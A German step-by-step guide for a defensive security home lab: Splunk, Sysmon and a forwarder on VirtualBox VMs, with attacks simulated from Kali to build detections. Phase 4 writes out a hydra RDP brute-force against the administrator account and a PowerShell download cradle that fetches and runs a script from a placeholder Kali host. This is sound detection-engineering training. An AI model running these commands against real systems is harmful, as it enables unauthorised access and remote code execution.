# 03 – Setup Guide (Schritt für Schritt)

## Phase 1: Umgebung vorbereiten

### 1.1 Virtualisierung einrichten
1. VirtualBox installieren (virtualbox.org)
2. Internes Netzwerk oder Host-Only-Netzwerk anlegen:
   `Datei → Host-Netzwerk-Manager → Erstellen`

### 1.2 VMs anlegen
1. **Splunk-VM**: Ubuntu Server 22.04 LTS installieren, 4 GB RAM, 40 GB Disk
2. **Windows-VM**: Windows 10/11 Evaluierungsversion installieren, 4 GB RAM, 60 GB Disk
3. **Kali-VM**: Offizielles Kali-VM-Image importieren, 2 GB RAM

Alle drei VMs auf denselben internen/Host-Only-Adapter setzen. IPs notieren (z.B. via `ip a` / `ipconfig`).

---

## Phase 2: Splunk Free installieren

### 2.1 Splunk herunterladen
```bash
# Auf der Ubuntu-VM
wget -O splunk.deb "https://download.splunk.com/products/splunk/releases/latest/linux/splunk-<version>-linux-2.6-amd64.deb"
sudo dpkg -i splunk.deb
```
> Account bei splunk.com nötig, um den Download-Link zu bekommen (kostenlos).

### 2.2 Splunk starten und Lizenz auswählen
```bash
sudo /opt/splunk/bin/splunk start --accept-license
```
- Bei der Ersteinrichtung: **Free License** auswählen (statt Trial)
- Admin-Account anlegen

### 2.3 Web-UI öffnen
- Browser: `http://<splunk-ip>:8000`
- Login mit Admin-Account

### 2.4 Empfangsport für Forwarder aktivieren
`Einstellungen → Forwarding and receiving → Configure receiving → New Receiving Port → 9997`

### 2.5 Index für Windows-Logs anlegen
`Einstellungen → Indexes → New Index` → Name: `winlogs`

---

## Phase 3: Windows-Client vorbereiten

### 3.1 Sysmon installieren
1. Sysmon herunterladen: Microsoft Sysinternals
2. Bewährte Community-Config herunterladen (z.B. SwiftOnSecurity sysmon-config)
3. Installieren:
```powershell
sysmon64.exe -accepteula -i sysmonconfig-export.xml
```

### 3.2 Splunk Universal Forwarder installieren
1. Universal Forwarder (Windows-Installer) herunterladen und installieren
2. Bei Installation: Deployment Server überspringen, Receiving-Indexer angeben:
   `<splunk-ip>:9997`

### 3.3 Inputs konfigurieren
Datei `C:\Program Files\SplunkUniversalForwarder\etc\system\local\inputs.conf`:
```ini
[WinEventLog://Security]
index = winlogs
disabled = false

[WinEventLog://System]
index = winlogs
disabled = false

[WinEventLog://Microsoft-Windows-Sysmon/Operational]
index = winlogs
disabled = false
renderXml = true
```

Forwarder neu starten:
```powershell
net stop SplunkForwarder
net start SplunkForwarder
```

### 3.4 Verifizieren
In Splunk-Suche:
```spl
index=winlogs | stats count by sourcetype
```
Wenn Daten ankommen: ✅ Setup erfolgreich.

---

## Phase 4: Angriffe simulieren (Kali)

### 4.1 Netzwerk-Scan
```bash
nmap -sV <windows-ip>
```
→ Erkennbar in Windows-Firewall-/Security-Logs

### 4.2 Brute-Force-Simulation (Beispiel RDP)
```bash
hydra -l administrator -P /usr/share/wordlists/rockyou.txt rdp://<windows-ip>
```
→ Erzeugt viele Event ID 4625 (Failed Logon) in Windows Security-Log

### 4.3 Verdächtige Tool-Ausführung (optional, falls Zugriff erlangt)
- PsExec-artige Remote-Ausführung
- PowerShell Download Cradle simulieren:
```powershell
powershell -c "IEX (New-Object Net.WebClient).DownloadString('http://<kali-ip>/test.ps1')"
```
→ Erzeugt Sysmon Event ID 1 (Process Create) mit auffälliger Command Line

### 4.4 Optional: Atomic Red Team
```powershell
Install-Module -Name invoke-atomicredteam -Scope CurrentUser
Import-Module invoke-atomicredteam
Invoke-AtomicTest T1059.001
```
→ Standardisierte, MITRE-ATT&CK-gemappte Tests, direkt mit Technique-ID

---

## Phase 5: Detections bauen und testen

Siehe [`detections/spl-queries.md`](../detections/spl-queries.md) für fertige Suchen.

Workflow pro Detection:
1. Angriff durchführen (Phase 4)
2. In Splunk nach den erwarteten Events suchen
3. SPL-Suche schreiben, die genau diese Events findet
4. Suche verfeinern (False Positives ausschließen)
5. Suche + Ergebnis-Screenshot dokumentieren

---

## Phase 6: Dokumentation abschließen

1. Screenshots von: Splunk-Dashboard, Suchergebnissen, Angriffs-Output in `screenshots/` ablegen
2. `docs/04-lessons-learned.md` ausfüllen
3. Repo committen und pushen:
```bash
git init
git add .
git commit -m "Initial security home lab setup"
git branch -M main
git remote add origin https://github.com/<dein-user>/security-home-lab.git
git push -u origin main
```
